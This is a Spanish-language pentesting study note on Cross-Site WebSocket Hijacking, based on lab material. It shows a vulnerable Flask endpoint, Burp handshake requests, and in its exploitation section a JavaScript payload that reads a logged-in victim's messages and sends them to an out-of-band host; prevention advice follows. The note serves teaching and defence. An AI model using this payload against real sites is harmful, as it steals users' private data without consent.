---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - WebSockets
Descripción: "El Cross-Site WebSocket Hijacking (CSWH) es el ataque propio de los WebSockets: un CSRF sobre el handshake del WebSocket"
Fecha de actualización: 2026-12-21
Nota previa: "[[03 - Explotación de SQLi vía WebSockets]]"
Nota siguiente: "[[05 - Autenticación y autorización en WebSockets]]"
Area: "[[WebSockets.base|WebSockets]]"
---

El `Cross-Site WebSocket Hijacking` (CSWH) es el ataque **propio** de los WebSockets: <mark style="background: #ADCCFFA6;">un [[01 - Fundamentos y defensas de CSRF|CSRF]] sobre el **handshake** del WebSocket</mark>. Su gravedad viene de un detalle del protocolo: los WebSockets **no** están tan atados a la Same-Origin Policy como las peticiones HTTP.

# Por qué CSWH es peor que un CSRF normal

En un [[01 - Fundamentos y defensas de CSRF|CSRF]] clásico, la SOP te deja **enviar** una petición cross-origin pero **no leer** la respuesta. Con WebSockets es distinto: <mark style="background: #FFB86CA6;">una vez establecida la conexión cross-origin, el atacante tiene acceso de **lectura y escritura** completo</mark> a los datos que fluyen por ella. Es un CSRF con respuesta legible.

# La vulnerabilidad

Una app de mensajería que ahora exige **login**. Usa prepared statements (no hay SQLi) y guarda la sesión en la cookie de Flask (`logged_in`, `user`). El endpoint WebSocket:

```python
@sock.route('/messages')
def messages(sock):
    if not session.get('logged_in'):
        sock.send('{"error":"Unauthorized"}')
        return
    while True:
        data = sock.receive(timeout=1)
        if data == '!get_messages':
            username = session.get('user', '')
            messages = fetch_messages(username)
            sock.send(json.dumps({'messages': [m[0] for m in messages]}))
```

<mark style="background: #FF5582A6;">El endpoint autentica **solo** con la cookie de sesión, sin token anti-CSRF ni validación del `Origin`</mark> → vulnerable a CSWH. El handshake que envía el navegador incluye la cookie:

```http
GET /messages HTTP/1.1
Host: 172.17.0.2
Connection: Upgrade
Upgrade: websocket
Origin: http://172.17.0.2
Cookie: session=eyJsb2dnZWRfaW4iOnRydWUsInVzZXIiOiJodGItc3RkbnQifQ...
Sec-WebSocket-Key: tVXWWL8gHBYaiixIRZvehw==
```

## Confirmar

Con [[01 - Análisis de WebSockets en Burp|Burp]] (clone del handshake), abrimos una conexión nueva cambiando el `Origin` a uno ajeno pero manteniendo la cookie de la víctima:

```http
GET /messages HTTP/1.1
Origin: http://crossdomain.htb
Cookie: session=eyJsb2dnZWRfaW4iOnRydWUs...
Upgrade: websocket
```

Enviamos `!get_messages` y el servidor **responde con los mensajes**. <mark style="background: #8000E1A6;">Si basta la cookie (sin validar el `Origin`), es CSWH</mark>.

# Explotación

Alojamos JS malicioso en un sitio nuestro. Cuando la víctima (logueada en la app) lo visita, su navegador abre la conexión WebSocket enviando **su** cookie de sesión, y —al no aplicar la SOP a los datos— nuestro código lee las respuestas como la víctima:

```html
<script>
const socket = new WebSocket('ws://172.17.0.2/messages');
socket.onopen = () => socket.send('!get_messages');
socket.addEventListener('message', ev => {
  fetch('http://<id>.oast.fun/', {method:'POST', mode:'no-cors', body: ev.data});
});
</script>
```

Cadena: el admin visita `cwshpayload.htb` → el JS abre la conexión como el admin → exfiltra sus mensajes a nuestro servidor OOB (Burp Collaborator / `interactsh`). Como la SOP no aplica, podemos mandar **múltiples** mensajes y reaccionar dinámicamente — control total del canal en el contexto de la víctima.

> [!warning]+ El caveat que lo mata hoy: SameSite
> <mark style="background: #FFB8EBA6;">Para que el CSWH funcione, la cookie de sesión debe tener `SameSite=None`</mark>. Los navegadores modernos aplican `SameSite=Lax` **por defecto** si el atributo no se especifica, lo que **impide** que la cookie viaje en la conexión cross-origin. Así que el CSWH "vainilla" hoy requiere una configuración deliberadamente insegura (`SameSite=None` sin más defensas). Sigue siendo relevante en apps mal configuradas, con `Origin` reflejado, o combinado con otras debilidades — pero el `SameSite=Lax` por defecto ha subido mucho el listón. Ver [[01 - Fundamentos y defensas de CSRF|SameSite y CSRF]].

# Prevención

Prevenir el CSRF sobre el handshake previene el CSWH:

- <mark style="background: #FFB86CA6;">**Validar el `Origin`**</mark> del handshake contra una allowlist.
- **Tokens anti-CSRF** en el handshake (no confiar solo en la cookie).
- **`SameSite=Lax`/`Strict`** en la cookie de sesión (defensa por defecto de los navegadores).

Cerramos las técnicas WebSocket. Las herramientas (websocat, STEWS) y la prevención general, en [[07 - Herramientas, detección y prevención de WebSockets|la nota de cierre]].

> [!info]+ La defensa moderna también cubre el handshake
> El handshake de un WebSocket es una petición HTTP normal, así que <mark style="background: #FFB8EBA6;">lleva `Sec-Fetch-Site` igual que cualquier otra</mark>: un middleware de [[09 - Fetch Metadata y el diseño anti-CSRF de 2026|Fetch Metadata]] que rechace lo que no sea `same-origin` cierra el CSWH sin tokens ni validación manual de `Origin`. En Go, `CrossOriginProtection` lo cubre de oficio. Es la razón por la que la recomendación de 2026 para CSWH ya no es "valida el `Origin`" sino "aplica la misma política de aislamiento que al resto de la API".

## Referencias

- PortSwigger — [Cross-site WebSocket hijacking](https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking)
- HTB Academy — *Session Security* / [[01 - Fundamentos y defensas de CSRF|CSRF]]
- HTB Academy — *Modern Web Exploitation Techniques* (base, 2023)
